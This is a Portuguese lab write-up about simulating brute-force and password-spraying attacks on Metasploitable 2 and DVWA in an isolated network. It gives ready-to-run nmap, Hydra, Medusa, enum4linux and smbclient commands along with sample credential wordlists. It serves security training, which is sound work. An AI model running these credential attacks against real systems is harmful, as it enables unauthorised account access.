# Simulação de Brute Force com Hydra

## Configuração de Laboratório
Utilizei o Virtual Box para criar o ambiente com duas máquinas virtuais: Kali Linux (atacante) e Metasploitable 2 (alvo). As duas máquinas foram configuradas para o modo de rede exclusiva (_host-only_).

![](https://t9014566484.p.clickup-attachments.com/t9014566484/1f9b0985-417f-4267-a6bc-208cc8560ef1/image.png)
## Teste de Conectividade
1. Na máquina _Metasploitable_ execute o comando _ip a_ para descobrir o endereço ip da máquina alvo.
2. No _Kali Linux_ rode o comando _ping -c 3 \[ip do alvo\]_ para enviar pacotes para a máquina alvo se houver respostas é porque a comunicação entre as máquinas está funcionando corretamente.
![](https://t9014566484.p.clickup-attachments.com/t9014566484/75444cc0-3137-4937-97e6-5d4d10bab8b3/image.png)
## Enumerando portas vulneráveis
1. Vamos rodar um comando para escanear algumas portas padrões que podem estar vulneráveis na máquina alvo.

```plain
nmap -sV -p 21,22,80,445,139 [ip da máquina alvo]
```

![](https://t9014566484.p.clickup-attachments.com/t9014566484/d470ba5e-bf11-4216-a083-9ee8a0527b17/image.png)
*   Sendo os parâmetros:
\-sV : verifica a versão do serviço que está rodando na porta
\-p : portas que serão testadas

![](https://t9014566484.p.clickup-attachments.com/t9014566484/473e59a1-fc52-47e7-b7f7-ce9a063097a7/image.png)

2\. No nosso laboratório o comando retorna que a porta FTP é uma das que estão vulneráveis. Dessa forma, vamos explorar essa porta através do comando _ftp \[ip do alvo\]_ se o retorno for "_Connected_" significa que a porta realmente está disponível.

![](https://t9014566484.p.clickup-attachments.com/t9014566484/e50669c3-6f71-44a9-a853-c1ea524968b7/image.png)
## Criando _wordlists_ para exploração
1. Para um ataque de brute force você cruza várias possibilidades de credenciais para isso você utiliza listas prontas ou personalizadas para o ataque. Nesse laboratório vamos usar duas listas personalizadas: users.txt que guarda os possíveis usuários e pass.txt que guarda as possíveis senhas.

```plain
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

![](https://t9014566484.p.clickup-attachments.com/t9014566484/6f3e0d31-4e86-4ac3-9018-46229a19d681/image.png)
## Executando o ataque brute force com Hydra

_Optei por usar o Hydra nesse laboratório pois ao usar o Medusa houve respostas inconclusivas e falsos positivos, obtive um resultado melhor com o framework utilizado aqui._

1. Para simular o ataque em formulários de login vamos usar a aplicação DVWA, para acessar abrimos no navegador o \[ipdoalvo\]/dvwa/index.php

![](https://t9014566484.p.clickup-attachments.com/t9014566484/2eecd186-1332-4d35-a174-e9d332b751e6/image.png)

1. Vamos rodar o comando:

```diff
hydra -L users.txt -P pass.txt [ip do alvo] http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" -t 6 -f
```

*   Sendo os parâmetros:
\-L : lista de usuários
\-P : lista de senhas
http-post-form: é o serviço que vamos explorar
\-t : número de threads
\-f : saída quando um login e senha for encontrado

O resultado será esse:
![](https://t9014566484.p.clickup-attachments.com/t9014566484/7339c1a4-2ef1-49ad-aa04-34d5fe63a446/image.png)
![](https://t9014566484.p.clickup-attachments.com/t9014566484/5da3417e-c42d-438f-bfc0-4a27f89f2620/image.png)
## Ataque spraying contra o serviço SMB
SMB _(Server Message Block)_ é um protocolo da rede da Microsoft, ele é responsável por compartilhar arquivos, pastas, impressoras, autenticar usuários e para comunicação entre máquinas Linux e Windows usando Samba.
O ataque _spraying_ tem o objetivo de testar credenciais discretamente sem bloquear nenhuma conta. Essa técnica de ataque furtiva usa uma senha de ataque, e testa em todos os usuários válidos encontrados com intervalos entre senhas para garantir a furtividade.

1. Vamos usar a ferramenta enum4linux para aplicar várias técnicas de enumeração para identificarmos informações importantes para a exploração do nosso alvo.

```diff
enum4linux -a [ip do alvo] | tee resultado.txt
```

1. A partir dessas informações vamos criar as _wordlists_ de usuários e de senhas.

```diff
echo -e "user\nmsfadmin\nservice" >  smb_users.txt
```

```diff
echo -e "password\n123456\nWelcome123\nmsfadmin" >  senhas_spray.txt
```

1. Agora vamos explorar o SMB com o Medusa com o comando:

```diff
medusa -h [ip do alvo] -U [wordlist usuarios] -P [wordlist senhas] -M smbnt -t 2 -T 50
```

O resultado será semelhante a esse:
![](https://t9014566484.p.clickup-attachments.com/t9014566484/5f7ccd07-143b-4df1-9f8a-17c1496633e3/image.png)
1. Após descobrir as credenciais corretas é só explorar a máquina alvo com o comando smbclient -L \[ip do alvo\] -U \[usuario encontrado\]
![](https://t9014566484.p.clickup-attachments.com/t9014566484/684ede20-c32f-40b5-bd13-0bbc10cdad68/image.png)